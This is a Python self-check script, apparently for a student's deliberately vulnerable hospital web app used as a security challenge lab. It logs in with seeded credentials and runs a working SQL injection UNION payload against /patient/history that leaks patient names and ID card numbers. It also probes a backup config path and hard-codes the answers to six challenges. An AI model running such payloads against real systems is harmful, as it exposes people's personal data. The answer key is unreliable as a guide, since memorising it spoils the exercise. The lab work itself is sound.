"""答辩前 60 秒自检：在运行中的容器里走一遍演示路径。

用法（在 web 容器内执行，依赖容器里的配置与种子数据）：

    docker cp scripts/demo_rehearsal.py medsecure-web:/tmp/
    docker exec medsecure-web python /tmp/demo_rehearsal.py

检查项：
 1. 首页与登录（patient1 / admin）可用
 2. 患者预约链路可下单
 3. /patient/history 的 Q04 注入面仍可 UNION 取值
 4. 六道挑战都能提交并判定正确，面板显示 6 / 6
 5. 个人流量页有记录、管理员告警页能加载规则

只读为主，唯一写入是 patient1 的一次预约（幂等，重复执行不会叠加）。
不会修改任何账号密码，因此不影响 doctor15 的 Q05 演示。
"""

from __future__ import annotations

import re
import sys

from app import create_app
from app.db import query_all, query_one

PASS = 'PASS'
FAIL = 'FAIL'
results: list[tuple[str, bool, str]] = []


def check(name: str, ok: bool, detail: str = '') -> None:
    results.append((name, ok, detail))
    flag = PASS if ok else FAIL
    print(f'[{flag}] {name}' + (f' — {detail}' if detail else ''))


def login(client, username: str, password: str):
    return client.post('/login', data={'username': username, 'password': password},
                       follow_redirects=True)


def main() -> int:
    app = create_app()

    # ---------- 1. 首页 / 登录 ----------
    patient = app.test_client()
    home = patient.get('/')
    home_text = home.get_data(as_text=True)
    check('首页可访问', home.status_code == 200 and '北京工商大学医院' in home_text,
          f'status={home.status_code}')

    r = login(patient, 'patient1', 'patient123')
    body = r.get_data(as_text=True)
    check('患者登录', r.status_code == 200 and '登录失败' not in body, 'patient1')

    # ---------- 2. 预约链路 ----------
    with app.app_context():
        schedule = query_one(
            'SELECT id, quota, booked_count FROM schedules '
            'WHERE work_date >= CURDATE() ORDER BY work_date, id LIMIT 1')
        challenge_rows = query_all(
            'SELECT id, title, target_key, resolver_type FROM challenges '
            'WHERE enabled = 1 ORDER BY id')
    if schedule is None:
        check('可预约排班存在', False, 'schedules 表没有未来排班')
    else:
        sid = schedule['id']
        detail = patient.get(f'/patient/book/{sid}')
        booked = patient.post(f'/patient/book/{sid}', follow_redirects=True)
        text = booked.get_data(as_text=True)
        ok = detail.status_code == 200 and booked.status_code == 200
        check('预约下单', ok, f'schedule={sid} status={booked.status_code}')
        check('预约结果可判定', ('预约成功' in text) or ('已预约' in text) or ('号源已满' in text),
              '页面有明确提示')

    # ---------- 3. Q04 注入面 ----------
    q04_answer = None
    payload = ("x' UNION SELECT 1,2,3,CONCAT(patient_name,'|',id_card),5,6,7 "
               'FROM search_records#')
    leak = patient.get('/patient/history', query_string={'doctor_name': payload})
    leak_text = leak.get_data(as_text=True)
    pairs = dict(re.findall(r'<td[^>]*>([^<|]+)\|([0-9Xx]{15,18})</td>', leak_text))
    q04_target = next((row['target_key'] for row in challenge_rows
                       if (row['resolver_type'] or '') == 'q04_idcard'), None)
    if q04_target and q04_target in pairs:
        q04_answer = pairs[q04_target][-6:]
    check('Q04 注入可取值', q04_answer is not None,
          f'target={q04_target} leaked={len(pairs)} 行')

    # ---------- 4. 六道挑战 ----------
    static_answers = {
        'static': None,  # 由题目 title 决定，见下
    }
    answers_by_title = {
        '遗忘的测试账户': 'test-account@medsecure.local',
        '废弃的旧管理门户': 'LGC-2026-0417',
        '越权的预约详情': 'BTBU-D-1003',
        '历史预约注入': q04_answer,
        '账户恢复逻辑缺陷': 'BTBU-D-1015',
        '归档路径穿越': 'MED-2026-0713',
    }

    for row in challenge_rows:
        title = row['title']
        answer = answers_by_title.get(title)
        if answer is None:
            # 标题不完全匹配时按 resolver 兜底
            answer = {'q04_idcard': q04_answer, 'doctor_staff_no': 'BTBU-D-1015',
                      'appointment_doctor_staff': 'BTBU-D-1003',
                      'q06_batch_code': 'MED-2026-0713',
                      'static': None}.get(row['resolver_type'] or '')
        if not answer:
            check(f"挑战 {row['id']} {title}", False, '自检脚本没有该题答案')
            continue
        resp = patient.post(f"/admin/{row['id']}/submit", data={'answer': answer},
                            follow_redirects=True)
        page = resp.get_data(as_text=True)
        check(f"挑战 {row['id']} {title}", '挑战完成' in page or '已通过' in page,
              f'提交 {answer}')

    panel = patient.get('/admin').get_data(as_text=True)
    m = re.search(r'已完成\s*(\d+)\s*/\s*(\d+)', panel)
    solved, total = (m.group(1), m.group(2)) if m else ('?', '?')
    check('挑战面板进度', m is not None and solved == total and total != '0',
          f'已完成 {solved} / {total}')

    # ---------- 5. F13 / F14 ----------
    panel_page = patient.get('/patient/traffic')
    panel_text = panel_page.get_data(as_text=True)
    token_match = re.search(r'name="token" value="([^"]+)"', panel_text)
    if token_match:
        patient.post('/patient/traffic', data={'token': token_match.group(1),
                                               'action': 'start'})
        # 制造几条真实的业务请求，供页面复盘（只记录白名单路由）
        patient.get('/')
        patient.get('/departments')
        patient.get('/doctors')
        patient.get('/search', query_string={'q': '内科'})
        patient.get('/search', query_string={'q': "x' UNION SELECT 1-- "})
        patient.get('/patient/appointments/2')
        patient.get('/backup/config.php')
        traffic = patient.get('/patient/traffic')
        traffic_text = traffic.get_data(as_text=True)
        rows = len(re.findall(r'<tr', traffic_text))
        check('个人流量页', traffic.status_code == 200 and rows > 3, f'表格行≈{rows}')
    else:
        check('个人流量页', False, '页面没有取到录制令牌')

    admin = app.test_client()
    login(admin, 'admin', 'admin123')
    alerts = admin.get('/system-admin/alerts')
    alerts_text = alerts.get_data(as_text=True)
    check('管理员告警页', alerts.status_code == 200 and ('检测规则' in alerts_text
                                                    or 'SQLI-' in alerts_text
                                                    or '规则' in alerts_text),
          f'status={alerts.status_code}')
    forbidden = patient.get('/system-admin/alerts')
    check('患者访问告警页被拒', forbidden.status_code in (302, 403),
          f'status={forbidden.status_code}')

    # ---------- 汇总 ----------
    failed = [name for name, ok, _ in results if not ok]
    print()
    print(f'自检结果：{len(results) - len(failed)} / {len(results)} 通过')
    if failed:
        print('未通过：' + '、'.join(failed))
        return 1
    print('全部通过，可以上台。')
    return 0


if __name__ == '__main__':
    sys.exit(main())
